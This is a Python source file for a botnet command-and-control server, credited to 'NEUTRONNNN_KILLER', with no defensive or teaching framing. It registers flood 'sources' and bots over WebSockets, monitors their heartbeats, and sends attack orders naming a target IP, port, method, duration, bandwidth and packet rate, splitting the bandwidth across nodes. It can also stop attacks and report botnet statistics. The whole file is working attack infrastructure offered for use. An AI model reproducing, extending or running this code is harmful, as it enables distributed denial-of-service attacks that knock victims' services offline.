# c2_server.py
"""
Central C2 Server - Manages bots and attack sources
Author: NEUTRONNNN_KILLER
"""

import asyncio
import json
import uuid
import time
from datetime import datetime
from typing import Dict, Set, Optional
import websockets
from websockets.server import serve
import threading

class C2Server:
    def __init__(self, host: str, port: int, secret_key: str):
        self.host = host
        self.port = port
        self.secret_key = secret_key
        
        # Connected clients
        self.sources: Dict[str, dict] = {}  # source_id -> connection info
        self.bots: Dict[str, dict] = {}  # bot_id -> connection info
        self.active_attacks: Dict[str, dict] = {}  # attack_id -> attack info
        
        # WebSocket connections
        self.source_connections: Dict[str, websockets.WebSocketServerProtocol] = {}
        self.bot_connections: Dict[str, websockets.WebSocketServerProtocol] = {}
        
        # Attack distribution
        self.attack_queue = asyncio.Queue()
        
    async def start(self):
        """Start C2 server"""
        async with serve(self.handle_connection, self.host, self.port):
            print(f"🔥 C2 Server running on {self.host}:{self.port}")
            await asyncio.Future()  # Run forever
    
    async def handle_connection(self, websocket: websockets.WebSocketServerProtocol, path: str):
        """Handle incoming WebSocket connections"""
        client_type = None
        client_id = None
        
        try:
            # Receive initial authentication
            auth_msg = await websocket.recv()
            auth_data = json.loads(auth_msg)
            
            if auth_data.get("type") == "source":
                # Source node authentication
                if auth_data.get("secret") == self.secret_key:
                    client_id = str(uuid.uuid4())
                    client_type = "source"
                    
                    # Register source
                    self.sources[client_id] = {
                        "id": client_id,
                        "bandwidth": auth_data.get("bandwidth", 0),
                        "ip": websocket.remote_address[0],
                        "connected_at": time.time(),
                        "status": "online"
                    }
                    self.source_connections[client_id] = websocket
                    
                    await websocket.send(json.dumps({
                        "type": "auth_response",
                        "status": "success",
                        "source_id": client_id
                    }))
                    
                    print(f"✅ Source connected: {client_id} ({auth_data.get('bandwidth')} Gbps)")
                    
                    # Start heartbeat monitoring
                    await self.monitor_source(websocket, client_id)
                else:
                    await websocket.close(1008, "Invalid secret key")
                    
            elif auth_data.get("type") == "bot":
                # Bot client authentication
                client_id = str(uuid.uuid4())
                client_type = "bot"
                
                self.bots[client_id] = {
                    "id": client_id,
                    "ip": websocket.remote_address[0],
                    "connected_at": time.time(),
                    "status": "online"
                }
                self.bot_connections[client_id] = websocket
                
                await websocket.send(json.dumps({
                    "type": "auth_response",
                    "status": "success",
                    "bot_id": client_id
                }))
                
                print(f"🤖 Bot connected: {client_id}")
                
                # Start heartbeat monitoring
                await self.monitor_bot(websocket, client_id)
                
        except Exception as e:
            print(f"Error handling connection: {e}")
        finally:
            # Cleanup on disconnect
            if client_type == "source" and client_id:
                self.sources.pop(client_id, None)
                self.source_connections.pop(client_id, None)
                print(f"❌ Source disconnected: {client_id}")
            elif client_type == "bot" and client_id:
                self.bots.pop(client_id, None)
                self.bot_connections.pop(client_id, None)
                print(f"❌ Bot disconnected: {client_id}")
    
    async def monitor_source(self, websocket: websockets.WebSocketServerProtocol, source_id: str):
        """Monitor source heartbeat"""
        try:
            while True:
                message = await asyncio.wait_for(websocket.recv(), timeout=30)
                data = json.loads(message)
                
                if data.get("type") == "heartbeat":
                    # Update source status
                    if source_id in self.sources:
                        self.sources[source_id]["last_heartbeat"] = time.time()
                        self.sources[source_id]["status"] = "online"
                        self.sources[source_id]["current_load"] = data.get("current_load", 0)
                        
                    # Send acknowledgement
                    await websocket.send(json.dumps({
                        "type": "heartbeat_ack",
                        "timestamp": time.time()
                    }))
                    
                elif data.get("type") == "attack_status":
                    # Update attack status from source
                    attack_id = data.get("attack_id")
                    if attack_id in self.active_attacks:
                        self.active_attacks[attack_id]["status"] = data.get("status")
                        
        except asyncio.TimeoutError:
            print(f"Source {source_id} heartbeat timeout - marking offline")
            if source_id in self.sources:
                self.sources[source_id]["status"] = "offline"
        except Exception as e:
            print(f"Source monitor error: {e}")
    
    async def monitor_bot(self, websocket: websockets.WebSocketServerProtocol, bot_id: str):
        """Monitor bot heartbeat"""
        try:
            while True:
                message = await asyncio.wait_for(websocket.recv(), timeout=60)
                data = json.loads(message)
                
                if data.get("type") == "heartbeat":
                    if bot_id in self.bots:
                        self.bots[bot_id]["last_heartbeat"] = time.time()
                        self.bots[bot_id]["status"] = "online"
                        
                    await websocket.send(json.dumps({
                        "type": "heartbeat_ack"
                    }))
                    
        except asyncio.TimeoutError:
            print(f"Bot {bot_id} heartbeat timeout - marking offline")
            if bot_id in self.bots:
                self.bots[bot_id]["status"] = "offline"
        except Exception as e:
            print(f"Bot monitor error: {e}")
    
    async def distribute_attack(self, attack_data: dict):
        """Distribute attack to all available sources and bots"""
        attack_id = str(uuid.uuid4())
        
        # Store attack info
        self.active_attacks[attack_id] = {
            "id": attack_id,
            "target": attack_data.get("target"),
            "port": attack_data.get("port"),
            "method": attack_data.get("method"),
            "duration": attack_data.get("duration"),
            "bandwidth": attack_data.get("bandwidth"),
            "pps": attack_data.get("pps"),
            "started_at": time.time(),
            "status": "distributing"
        }
        
        # Prepare attack command
        attack_command = {
            "type": "attack",
            "attack_id": attack_id,
            "target_ip": attack_data.get("target"),
            "target_port": attack_data.get("port"),
            "method": attack_data.get("method"),
            "duration": attack_data.get("duration"),
            "bandwidth_gbps": attack_data.get("bandwidth") / max(1, len(self.source_connections)),
            "pps": attack_data.get("pps") // max(1, len(self.source_connections))
        }
        
        # Send to all online sources
        for source_id, websocket in self.source_connections.items():
            if self.sources.get(source_id, {}).get("status") == "online":
                try:
                    await websocket.send(json.dumps(attack_command))
                except Exception as e:
                    print(f"Failed to send attack to source {source_id}: {e}")
        
        # Send to bots as well (for additional power)
        bot_command = {
            "type": "attack",
            "attack_id": attack_id,
            "target_ip": attack_data.get("target"),
            "target_port": attack_data.get("port"),
            "method": attack_data.get("method"),
            "duration": attack_data.get("duration")
        }
        
        for bot_id, websocket in self.bot_connections.items():
            if self.bots.get(bot_id, {}).get("status") == "online":
                try:
                    await websocket.send(json.dumps(bot_command))
                except Exception as e:
                    print(f"Failed to send attack to bot {bot_id}: {e}")
        
        self.active_attacks[attack_id]["status"] = "running"
        return attack_id
    
    async def stop_attack(self, attack_id: str):
        """Stop ongoing attack"""
        if attack_id in self.active_attacks:
            stop_command = {
                "type": "stop_attack",
                "attack_id": attack_id
            }
            
            # Send stop to all sources
            for websocket in self.source_connections.values():
                try:
                    await websocket.send(json.dumps(stop_command))
                except:
                    pass
            
            # Send stop to all bots
            for websocket in self.bot_connections.values():
                try:
                    await websocket.send(json.dumps(stop_command))
                except:
                    pass
            
            self.active_attacks[attack_id]["status"] = "stopped"
            self.active_attacks[attack_id]["ended_at"] = time.time()
            return True
        
        return False
    
    def get_stats(self) -> dict:
        """Get C2 server statistics"""
        return {
            "total_sources": len([s for s in self.sources.values() if s["status"] == "online"]),
            "total_bots": len([b for b in self.bots.values() if b["status"] == "online"]),
            "total_bandwidth": sum(s.get("bandwidth", 0) for s in self.sources.values() if s["status"] == "online"),
            "active_attacks": len([a for a in self.active_attacks.values() if a["status"] == "running"]),
            "sources": list(self.sources.values()),
            "bots": list(self.bots.values())
        }